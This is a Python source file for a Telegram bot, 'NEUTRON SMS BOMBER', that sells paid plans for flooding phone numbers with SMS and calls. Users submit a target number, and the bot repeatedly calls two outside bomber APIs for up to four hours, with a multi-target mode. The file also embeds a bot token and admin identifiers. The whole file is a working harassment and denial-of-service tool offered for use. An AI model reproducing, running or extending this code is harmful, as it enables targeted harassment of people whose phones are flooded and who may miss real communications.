import logging
import asyncio
import time
import random
from datetime import datetime, timedelta
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, ContextTypes, CallbackQueryHandler, MessageHandler, filters
import aiohttp
from flask import Flask, render_template_string
import threading

# Flask app for web server
app = Flask(__name__)

HTML_PAGE = '''
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>NEUTRON SMS BOMBER</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { background: #0a0a0a; min-height: 100vh; display: flex; justify-content: center; align-items: center; font-family: 'Courier New', monospace; }
        .container { background: linear-gradient(145deg, #1a1a2e, #16213e); border-radius: 20px; padding: 50px 60px; text-align: center; border: 2px solid #e94560; box-shadow: 0 0 50px rgba(233, 69, 96, 0.3); animation: glow 2s ease-in-out infinite alternate; }
        @keyframes glow { from { box-shadow: 0 0 30px rgba(233, 69, 96, 0.2); } to { box-shadow: 0 0 60px rgba(233, 69, 96, 0.5); } }
        .status-icon { font-size: 80px; margin-bottom: 20px; animation: pulse 1.5s ease-in-out infinite; }
        @keyframes pulse { 0%, 100% { transform: scale(1); } 50% { transform: scale(1.1); } }
        h1 { color: #e94560; font-size: 36px; letter-spacing: 3px; text-shadow: 0 0 20px rgba(233, 69, 96, 0.5); margin-bottom: 15px; }
        .status-text { color: #00ff88; font-size: 24px; font-weight: bold; letter-spacing: 2px; animation: blink 1s step-end infinite; }
        @keyframes blink { 0%, 100% { opacity: 1; } 50% { opacity: 0; } }
        .sub-text { color: #8892b0; font-size: 14px; margin-top: 20px; letter-spacing: 1px; }
        .line { width: 100%; height: 2px; background: linear-gradient(90deg, transparent, #e94560, transparent); margin: 20px 0; }
        .info { color: #ccd6f6; font-size: 14px; margin-top: 10px; }
        .info span { color: #e94560; font-weight: bold; }
        .footer { color: #8892b0; font-size: 12px; margin-top: 20px; opacity: 0.6; }
    </style>
</head>
<body>
    <div class="container">
        <div class="status-icon">🤖</div>
        <h1>NEUTRON BOMBER</h1>
        <div class="line"></div>
        <div class="status-text">▶ BOT IS RUNNING... 🚀</div>
        <div class="line"></div>
        <div class="info">⚡ Status: <span>ACTIVE</span></div>
        <div class="info">💣 SMS Bomber Bot</div>
        <div class="info">👑 Admin: <span>@rohitxofficial</span></div>
        <div class="footer">© 2026 NEUTRON | All Rights Reserved</div>
    </div>
</body>
</html>
'''

@app.route('/')
def home():
    return render_template_string(HTML_PAGE)

def run_flask():
    app.run(host='0.0.0.0', port=8080)

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

BOT_TOKEN = "8743115748:AAHxx19Jc6t5sVcEiwXs7u7mI_DE2u5q1uY"
ADMIN_IDS = [8509857910]
ADMIN_USERNAME = "@rohitxofficial"

users_data = {}
active_attacks = {}
premium_keys = {}
blocked_users = []

APIS = [
    {"name": "API 1", "url": "http://call-api-working.vercel.app/bomb/"},
    {"name": "API 2", "url": "https://bomber-api-23q5.onrender.com/bomb/"}
]

PREMIUM_PLANS = {
    "1day": {"name": "1 Day", "validity_days": 1, "price": "💸₹19", "attack_duration": 240},
    "15days": {"name": "15 Days", "validity_days": 15, "price": "💸₹149", "attack_duration": 240},
    "30days": {"name": "30 Days", "validity_days": 30, "price": "💸₹199", "attack_duration": 240}
}

PREMIUM_ATTACK_DURATION = 240

async def send_sms(phone):
    try:
        api = random.choice(APIS)
        url = f"{api['url']}{phone}/2"
        async with aiohttp.ClientSession() as session:
            async with session.get(url, timeout=5) as response:
                return response.status == 200
    except:
        return False

def is_admin(user_id): return user_id in ADMIN_IDS
def is_blocked(user_id): return str(user_id) in blocked_users

def is_premium(user_id):
    user_str = str(user_id)
    if user_str in users_data and "premium_until" in users_data[user_str]:
        return datetime.now() < datetime.fromisoformat(users_data[user_str]["premium_until"])
    return False

def get_premium_time_left(user_id):
    user_str = str(user_id)
    if user_str in users_data and "premium_until" in users_data[user_str]:
        premium_until = datetime.fromisoformat(users_data[user_str]["premium_until"])
        time_left = premium_until - datetime.now()
        if time_left.total_seconds() > 0:
            return time_left
    return timedelta(0)

def add_premium_user(user_id, plan_type):
    user_str = str(user_id)
    validity_days = PREMIUM_PLANS[plan_type]["validity_days"]
    premium_until = datetime.now() + timedelta(days=validity_days)
    if user_str not in users_data:
        users_data[user_str] = {}
    users_data[user_str]["premium_until"] = premium_until.isoformat()
    users_data[user_str]["plan_type"] = plan_type
    return True

def remove_premium_user(user_id):
    user_str = str(user_id)
    if user_str in users_data:
        if "premium_until" in users_data[user_str]:
            del users_data[user_str]["premium_until"]
        if "plan_type" in users_data[user_str]:
            del users_data[user_str]["plan_type"]
        return True
    return False

def block_user(user_id):
    user_str = str(user_id)
    if user_str not in blocked_users:
        blocked_users.append(user_str)
        return True
    return False

def unblock_user(user_id):
    user_str = str(user_id)
    if user_str in blocked_users:
        blocked_users.remove(user_str)
        return True
    return False

def stop_user_attack(user_id):
    stopped = False
    for attack_id in list(active_attacks.keys()):
        if active_attacks[attack_id]["user_id"] == user_id:
            del active_attacks[attack_id]
            stopped = True
    return stopped

def stop_my_attack(user_id):
    return stop_user_attack(user_id)

def create_premium_key(plan_type="1day"):
    key = f"PREMIUM_{plan_type}_{int(time.time())}"
    premium_keys[key] = {"plan_type": plan_type, "created_at": datetime.now().isoformat(), "used": False}
    return key

def use_premium_key(key, user_id):
    if key in premium_keys and not premium_keys[key]["used"]:
        premium_keys[key]["used"] = True
        premium_keys[key]["used_by"] = user_id
        add_premium_user(user_id, premium_keys[key]["plan_type"])
        return True
    return False

def create_progress_bar(percentage, length=10):
    filled = int(length * percentage / 100)
    return '█' * filled + '░' * (length - filled)

def get_main_keyboard(user_id):
    keyboard = []
    if is_admin(user_id):
        keyboard.append([InlineKeyboardButton("👑 Admin Panel", callback_data="admin_panel")])
    if is_premium(user_id):
        time_left = get_premium_time_left(user_id)
        if time_left.total_seconds() > 0:
            days = time_left.days
            hours = time_left.seconds // 3600
            minutes = (time_left.seconds % 3600) // 60
            time_text = f"{days}d {hours}h {minutes}m" if days > 0 else f"{hours}h {minutes}m"
            keyboard.append([InlineKeyboardButton(f"💎 Premium ({time_text})", callback_data="premium_attack")])
        else:
            keyboard.append([InlineKeyboardButton("💎 Premium Attack", callback_data="premium_attack")])
        keyboard.extend([
            [InlineKeyboardButton("🎯 Multi Attack", callback_data="multi_attack")],
            [InlineKeyboardButton("⏹️ Stop My Attack", callback_data="stop_my_attack")],
            [InlineKeyboardButton("📊 My Stats", callback_data="my_stats")]
        ])
    else:
        keyboard.extend([
            [InlineKeyboardButton("🆓 Free (5 Min)", callback_data="free_attack")],
            [InlineKeyboardButton("💎 Buy Premium", callback_data="buy_premium")],
            [InlineKeyboardButton("🔑 Use Premium Code", callback_data="use_code")],
            [InlineKeyboardButton("⏹️ Stop My Attack", callback_data="stop_my_attack")]
        ])
    keyboard.append([InlineKeyboardButton("ℹ️ Help", callback_data="help")])
    return InlineKeyboardMarkup(keyboard)

def get_attack_keyboard():
    return InlineKeyboardMarkup([[InlineKeyboardButton("⏹️ STOP ATTACK", callback_data="stop_my_attack")]])

def get_premium_plans_keyboard():
    keyboard = [
        [InlineKeyboardButton("1 Day - 💸₹19", callback_data="plan_1day")],
        [InlineKeyboardButton("15 Days - 💸₹149", callback_data="plan_15days")],
        [InlineKeyboardButton("30 Days - 💸₹199", callback_data="plan_30days")],
        [InlineKeyboardButton("📞 Contact Admin", url=f"https://t.me/{ADMIN_USERNAME[1:]}")],
        [InlineKeyboardButton("🔙 Back", callback_data="back_main")]
    ]
    return InlineKeyboardMarkup(keyboard)

def get_admin_keyboard():
    keyboard = [
        [InlineKeyboardButton("👥 User Management", callback_data="admin_users")],
        [InlineKeyboardButton("🔑 Premium Keys", callback_data="admin_keys")],
        [InlineKeyboardButton("🚫 Block Users", callback_data="admin_block")],
        [InlineKeyboardButton("⏹️ Stop Attacks", callback_data="admin_stop")],
        [InlineKeyboardButton("📊 Stats", callback_data="admin_stats")],
        [InlineKeyboardButton("🔙 Main Menu", callback_data="back_main")]
    ]
    return InlineKeyboardMarkup(keyboard)

def get_user_management_keyboard():
    keyboard = [
        [InlineKeyboardButton("➕ Add Premium", callback_data="add_premium")],
        [InlineKeyboardButton("➖ Remove Premium", callback_data="remove_premium")],
        [InlineKeyboardButton("👀 View Users", callback_data="view_users")],
        [InlineKeyboardButton("🔙 Admin Panel", callback_data="admin_panel")]
    ]
    return InlineKeyboardMarkup(keyboard)

def get_premium_keys_keyboard():
    keyboard = [
        [InlineKeyboardButton("🔑 Generate Key", callback_data="generate_key")],
        [InlineKeyboardButton("📋 Key List", callback_data="key_list")],
        [InlineKeyboardButton("🔙 Admin Panel", callback_data="admin_panel")]
    ]
    return InlineKeyboardMarkup(keyboard)

def get_plan_selection_keyboard():
    keyboard = [
        [InlineKeyboardButton("1 Day", callback_data="admin_plan_1day")],
        [InlineKeyboardButton("15 Days", callback_data="admin_plan_15days")],
        [InlineKeyboardButton("30 Days", callback_data="admin_plan_30days")],
        [InlineKeyboardButton("🔙 Back", callback_data="admin_keys")]
    ]
    return InlineKeyboardMarkup(keyboard)

def get_block_users_keyboard():
    keyboard = [
        [InlineKeyboardButton("🚫 Block User", callback_data="block_user")],
        [InlineKeyboardButton("✅ Unblock User", callback_data="unblock_user")],
        [InlineKeyboardButton("👀 Blocked List", callback_data="blocked_list")],
        [InlineKeyboardButton("🔙 Admin Panel", callback_data="admin_panel")]
    ]
    return InlineKeyboardMarkup(keyboard)

def get_cancel_keyboard():
    return InlineKeyboardMarkup([[InlineKeyboardButton("❌ Cancel", callback_data="cancel")]])

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if is_blocked(user_id):
        await update.message.reply_text("🚫 You are blocked from using this bot.")
        return
    if is_admin(user_id):
        welcome_text = "👑 **Admin Mode**\n\n"
    elif is_premium(user_id):
        time_left = get_premium_time_left(user_id)
        if time_left.total_seconds() > 0:
            days = time_left.days
            hours = time_left.seconds // 3600
            minutes = (time_left.seconds % 3600) // 60
            time_text = f"{days}d {hours}h {minutes}m" if days > 0 else f"{hours}h {minutes}m"
            welcome_text = f"💎 **Premium User** ({time_text} left)\n\n"
        else:
            welcome_text = "💎 **Premium User**\n\n"
    else:
        welcome_text = "🆓 **Free User** (5 minutes per attack)\n\n"
    welcome_text += "💣 **SMS Bomber Bot**\n\nJust send phone number to start bombing!\n\n⏹️ **Stop Button Available During Attacks**"
    await update.message.reply_text(welcome_text, parse_mode='Markdown', reply_markup=get_main_keyboard(user_id))

async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    user_id = query.from_user.id
    if is_blocked(user_id):
        await query.edit_message_text("🚫 You are blocked from using this bot.")
        return
    data = query.data

    if data == "stop_my_attack":
        if stop_my_attack(user_id):
            await query.edit_message_text("⏹️ **Attack Stopped!**", reply_markup=get_main_keyboard(user_id))
        else:
            await query.edit_message_text("ℹ️ **No Active Attack**", reply_markup=get_main_keyboard(user_id))
        return

    if data == "buy_premium":
        await query.edit_message_text("💎 **Premium Plans**\n\nAll plans have 4 hours attack duration\n\nSelect a plan:", parse_mode='Markdown', reply_markup=get_premium_plans_keyboard())
    elif data.startswith("plan_"):
        plan_id = data.replace("plan_", "")
        if plan_id in PREMIUM_PLANS:
            plan_data = PREMIUM_PLANS[plan_id]
            await query.edit_message_text(f"💎 **{plan_data['name']} Plan**\n\n**Validity:** {plan_data['name']}\n**Price:** {plan_data['price']}\n**Attack Duration:** 4 Hours\n\n📞 **Contact {ADMIN_USERNAME} to purchase!**", parse_mode='Markdown', reply_markup=get_premium_plans_keyboard())
    elif data == "use_code":
        context.user_data['waiting_for_code'] = True
        await query.edit_message_text("🔑 **Enter Premium Code**", parse_mode='Markdown', reply_markup=get_cancel_keyboard())

    elif data == "admin_panel" and is_admin(user_id):
        await query.edit_message_text(f"👑 **Admin Panel**\n\nTotal Users: {len(users_data)}\nPremium: {len([u for u in users_data.values() if 'premium_until' in u])}\nBlocked: {len(blocked_users)}\nActive Attacks: {len(active_attacks)}", parse_mode='Markdown', reply_markup=get_admin_keyboard())
    elif data == "admin_users" and is_admin(user_id):
        await query.edit_message_text("👥 **User Management**", reply_markup=get_user_management_keyboard())
    elif data == "add_premium" and is_admin(user_id):
        context.user_data['admin_action'] = 'add_premium'
        await query.edit_message_text("➕ Send user ID:", reply_markup=get_cancel_keyboard())
    elif data == "remove_premium" and is_admin(user_id):
        context.user_data['admin_action'] = 'remove_premium'
        await query.edit_message_text("➖ Send user ID:", reply_markup=get_cancel_keyboard())
    elif data == "view_users" and is_admin(user_id):
        if not users_data:
            await query.edit_message_text("📭 No users found.", reply_markup=get_user_management_keyboard())
            return
        users_text = "👥 **Users List**\n\n"
        for i, (uid, user_data) in enumerate(list(users_data.items())[:15]):
            if "premium_until" in user_data:
                premium_until = datetime.fromisoformat(user_data["premium_until"])
                time_left = premium_until - datetime.now()
                if time_left.total_seconds() > 0:
                    days = time_left.days
                    hours = time_left.seconds // 3600
                    status = f"💎 {days}d {hours}h"
                else:
                    status = "💎 Expired"
            else:
                status = "🆓 Free"
            users_text += f"• {uid} - {status}\n"
        await query.edit_message_text(users_text, reply_markup=get_user_management_keyboard())
    elif data == "admin_keys" and is_admin(user_id):
        unused_keys = len([k for k in premium_keys.values() if not k["used"]])
        await query.edit_message_text(f"🔑 **Premium Keys**\nUnused: {unused_keys}\nTotal: {len(premium_keys)}", reply_markup=get_premium_keys_keyboard())
    elif data == "generate_key" and is_admin(user_id):
        await query.edit_message_text("🔑 Select plan:", reply_markup=get_plan_selection_keyboard())
    elif data.startswith("admin_plan_") and is_admin(user_id):
        plan_id = data.replace("admin_plan_", "")
        if plan_id in PREMIUM_PLANS:
            key = create_premium_key(plan_id)
            plan_data = PREMIUM_PLANS[plan_id]
            await query.edit_message_text(f"🔑 **Key Generated**\n\nPlan: {plan_data['name']}\nKey: `{key}`", parse_mode='Markdown', reply_markup=get_premium_keys_keyboard())
    elif data == "key_list" and is_admin(user_id):
        if not premium_keys:
            await query.edit_message_text("📭 No keys.", reply_markup=get_premium_keys_keyboard())
            return
        key_text = "🔑 **Keys**\n\n"
        for key, key_data in list(premium_keys.items())[:10]:
            status = "✅ Used" if key_data["used"] else "🆓 Available"
            plan_name = PREMIUM_PLANS[key_data["plan_type"]]["name"]
            key_text += f"• {key}\n  {plan_name} - {status}\n"
        await query.edit_message_text(key_text, reply_markup=get_premium_keys_keyboard())
    elif data == "admin_block" and is_admin(user_id):
        await query.edit_message_text("🚫 **Block Users**", reply_markup=get_block_users_keyboard())
    elif data == "block_user" and is_admin(user_id):
        context.user_data['admin_action'] = 'block_user'
        await query.edit_message_text("🚫 Send user ID:", reply_markup=get_cancel_keyboard())
    elif data == "unblock_user" and is_admin(user_id):
        context.user_data['admin_action'] = 'unblock_user'
        await query.edit_message_text("✅ Send user ID:", reply_markup=get_cancel_keyboard())
    elif data == "blocked_list" and is_admin(user_id):
        if not blocked_users:
            await query.edit_message_text("📭 No blocked users.", reply_markup=get_block_users_keyboard())
            return
        blocked_text = "🚫 **Blocked Users**\n\n" + "\n".join([f"• {uid}" for uid in blocked_users[:15]])
        await query.edit_message_text(blocked_text, reply_markup=get_block_users_keyboard())
    elif data == "admin_stop" and is_admin(user_id):
        context.user_data['admin_action'] = 'stop_attack'
        await query.edit_message_text("⏹️ Send user ID:", reply_markup=get_cancel_keyboard())
    elif data == "admin_stats" and is_admin(user_id):
        total_requests = sum(attack.get("requests_sent", 0) for attack in active_attacks.values())
        total_success = sum(attack.get("success_count", 0) for attack in active_attacks.values())
        await query.edit_message_text(f"📊 **Stats**\n\nUsers: {len(users_data)}\nPremium: {len([u for u in users_data.values() if 'premium_until' in u])}\nBlocked: {len(blocked_users)}\nActive: {len(active_attacks)}\nRequests: {total_requests}\nSuccess: {total_success}", parse_mode='Markdown', reply_markup=get_admin_keyboard())
    elif data in ["free_attack", "premium_attack"]:
        if data == "free_attack" and is_premium(user_id):
            await query.edit_message_text("❌ You are premium! Use premium attack.", reply_markup=get_main_keyboard(user_id))
            return
        context.user_data['attack_type'] = data
        duration = 5 if data == "free_attack" else PREMIUM_ATTACK_DURATION
        await query.edit_message_text(f"{'🆓' if data == 'free_attack' else '💎'} **Attack**\n\n⏰ Duration: {duration} minutes\n📱 Send phone number:", parse_mode='Markdown', reply_markup=get_cancel_keyboard())
    elif data == "multi_attack" and is_premium(user_id):
        context.user_data['attack_type'] = 'multi_attack'
        await query.edit_message_text("🎯 **Multi Attack**\n\nSend numbers (comma separated):", parse_mode='Markdown', reply_markup=get_cancel_keyboard())
    elif data == "my_stats":
        if is_premium(user_id):
            time_left = get_premium_time_left(user_id)
            if time_left.total_seconds() > 0:
                days = time_left.days
                hours = time_left.seconds // 3600
                minutes = (time_left.seconds % 3600) // 60
                time_text = f"{days}d {hours}h {minutes}m" if days > 0 else f"{hours}h {minutes}m"
                stats_text = f"💎 **Premium User**\n\nTime Left: {time_text}"
            else:
                stats_text = "💎 **Premium User**"
        else:
            stats_text = "🆓 **Free User**\n\n5 minutes per attack"
        await query.edit_message_text(stats_text, reply_markup=get_main_keyboard(user_id))
    elif data == "help":
        help_text = f"💣 **SMS Bomber Bot**\n\n**Free:** 5 minutes\n**Premium:** 4 hours\n**Plans:** 1 Day, 15 Days, 30 Days\n**Admin:** {ADMIN_USERNAME}"
        await query.edit_message_text(help_text, parse_mode='Markdown', reply_markup=get_main_keyboard(user_id))
    elif data == "back_main":
        context.user_data.clear()
        await query.edit_message_text("🔙 Main Menu", reply_markup=get_main_keyboard(user_id))
    elif data == "cancel":
        context.user_data.clear()
        await query.edit_message_text("❌ Cancelled", reply_markup=get_main_keyboard(user_id))

async def handle_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    text = update.message.text.strip()
    if is_blocked(user_id):
        await update.message.reply_text("🚫 You are blocked.")
        return
    if context.user_data.get('waiting_for_code'):
        context.user_data['waiting_for_code'] = False
        if use_premium_key(text, user_id):
            plan_type = users_data[str(user_id)]["plan_type"]
            plan_name = PREMIUM_PLANS[plan_type]["name"]
            await update.message.reply_text(f"🎉 **Premium Activated!**\n\nPlan: {plan_name}", reply_markup=get_main_keyboard(user_id))
        else:
            await update.message.reply_text("❌ Invalid code!", reply_markup=get_main_keyboard(user_id))
        return
    if is_admin(user_id) and context.user_data.get('admin_action'):
        action = context.user_data['admin_action']
        context.user_data['admin_action'] = None
        if action == 'add_premium' and text.isdigit():
            add_premium_user(int(text), "1day")
            await update.message.reply_text(f"✅ Premium added to {text}", reply_markup=get_admin_keyboard())
        elif action == 'remove_premium' and text.isdigit():
            remove_premium_user(int(text))
            await update.message.reply_text(f"✅ Premium removed from {text}", reply_markup=get_admin_keyboard())
        elif action == 'block_user' and text.isdigit():
            block_user(int(text))
            await update.message.reply_text(f"✅ User {text} blocked", reply_markup=get_admin_keyboard())
        elif action == 'unblock_user' and text.isdigit():
            unblock_user(int(text))
            await update.message.reply_text(f"✅ User {text} unblocked", reply_markup=get_admin_keyboard())
        elif action == 'stop_attack' and text.isdigit():
            if stop_user_attack(int(text)):
                await update.message.reply_text(f"✅ Attack stopped for {text}", reply_markup=get_admin_keyboard())
            else:
                await update.message.reply_text(f"❌ No active attack for {text}", reply_markup=get_admin_keyboard())
        else:
            await update.message.reply_text("❌ Invalid", reply_markup=get_admin_keyboard())
        return
    if context.user_data.get('attack_type'):
        attack_type = context.user_data['attack_type']
        context.user_data['attack_type'] = None
        if attack_type in ['free_attack', 'premium_attack']:
            if text.isdigit() and len(text) >= 10:
                phone = text
                duration = 5 if attack_type == 'free_attack' else PREMIUM_ATTACK_DURATION
                status_msg = await update.message.reply_text(f"{'🆓' if attack_type == 'free_attack' else '💎'} **Starting Attack**\n\n📱 Target: `{phone}`\n⏰ Duration: {duration} minutes\n\n{create_progress_bar(0)} 0%", parse_mode='Markdown', reply_markup=get_attack_keyboard())
                asyncio.create_task(run_bombing(user_id, [phone], duration, status_msg, context))
            else:
                await update.message.reply_text("❌ Invalid number!", reply_markup=get_main_keyboard(user_id))
        elif attack_type == 'multi_attack' and is_premium(user_id):
            phones = [p.strip() for p in text.split(',') if p.strip().isdigit() and len(p.strip()) >= 10]
            if phones:
                status_msg = await update.message.reply_text(f"🎯 **Multi Attack**\n\n📱 Targets: {len(phones)}\n⏰ Duration: {PREMIUM_ATTACK_DURATION} minutes", parse_mode='Markdown', reply_markup=get_attack_keyboard())
                asyncio.create_task(run_bombing(user_id, phones[:3], PREMIUM_ATTACK_DURATION, status_msg, context))
            else:
                await update.message.reply_text("❌ Invalid numbers!", reply_markup=get_main_keyboard(user_id))
        return
    if text.isdigit() and len(text) >= 10:
        phone = text
        duration = PREMIUM_ATTACK_DURATION if is_premium(user_id) else 5
        status_msg = await update.message.reply_text(f"{'💎' if is_premium(user_id) else '🆓'} **Starting Attack**\n\n📱 Target: `{phone}`\n⏰ Duration: {duration} minutes", parse_mode='Markdown', reply_markup=get_attack_keyboard())
        asyncio.create_task(run_bombing(user_id, [phone], duration, status_msg, context))
    else:
        await update.message.reply_text("💣 **SMS Bomber Bot**\n\nSend phone number to start!", parse_mode='Markdown', reply_markup=get_main_keyboard(user_id))

async def run_bombing(user_id, phones, duration_minutes, status_msg, context):
    attack_id = f"{user_id}_{int(time.time())}"
    active_attacks[attack_id] = {'user_id': user_id, 'phones': phones, 'start_time': time.time(), 'requests_sent': 0, 'success_count': 0}
    duration_seconds = duration_minutes * 60
    end_time = time.time() + duration_seconds
    update_interval = 5
    last_update = time.time()
    while time.time() < end_time and attack_id in active_attacks:
        try:
            current_phone = phones[active_attacks[attack_id]['requests_sent'] % len(phones)]
            success = await send_sms(current_phone)
            active_attacks[attack_id]['requests_sent'] += 1
            if success:
                active_attacks[attack_id]['success_count'] += 1
            current_time = time.time()
            if current_time - last_update >= update_interval:
                elapsed = current_time - active_attacks[attack_id]['start_time']
                progress = min(100, (elapsed / duration_seconds) * 100)
                time_left = max(0, end_time - current_time)
                status_text = f"{'💎' if is_premium(user_id) else '🆓'} **Bombing**\n\n📱 Target: `{current_phone}`\n📊 Requests: {active_attacks[attack_id]['requests_sent']}\n✅ Success: {active_attacks[attack_id]['success_count']}\n⏰ Left: {int(time_left//60)}m {int(time_left%60)}s\n\n{create_progress_bar(progress)} {progress:.1f}%"
                try:
                    await context.bot.edit_message_text(chat_id=status_msg.chat_id, message_id=status_msg.message_id, text=status_text, parse_mode='Markdown', reply_markup=get_attack_keyboard())
                except: pass
                last_update = current_time
            await asyncio.sleep(0.5)
        except: await asyncio.sleep(1)
    if attack_id in active_attacks:
        stats = active_attacks[attack_id]
        del active_attacks[attack_id]
        try:
            await context.bot.edit_message_text(chat_id=status_msg.chat_id, message_id=status_msg.message_id, text=f"✅ **Complete!**\n\nRequests: {stats['requests_sent']}\nSuccess: {stats['success_count']}", parse_mode='Markdown', reply_markup=get_main_keyboard(user_id))
        except: pass

def run_bot():
    print("💣 SMS BOMBER BOT STARTED!")
    print(f"👑 Admin: {ADMIN_USERNAME}")
    print("💎 3 Premium Plans: 1 Day, 15 Days, 30 Days")
    app_bot = Application.builder().token(BOT_TOKEN).build()
    app_bot.add_handler(CommandHandler("start", start))
    app_bot.add_handler(CallbackQueryHandler(button_handler))
    app_bot.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))
    print("✅ Bot is running...")
    app_bot.run_polling()

if __name__ == "__main__":
    # Flask thread start
    flask_thread = threading.Thread(target=run_flask)
    flask_thread.daemon = True
    flask_thread.start()
    
    # Bot start
    run_bot()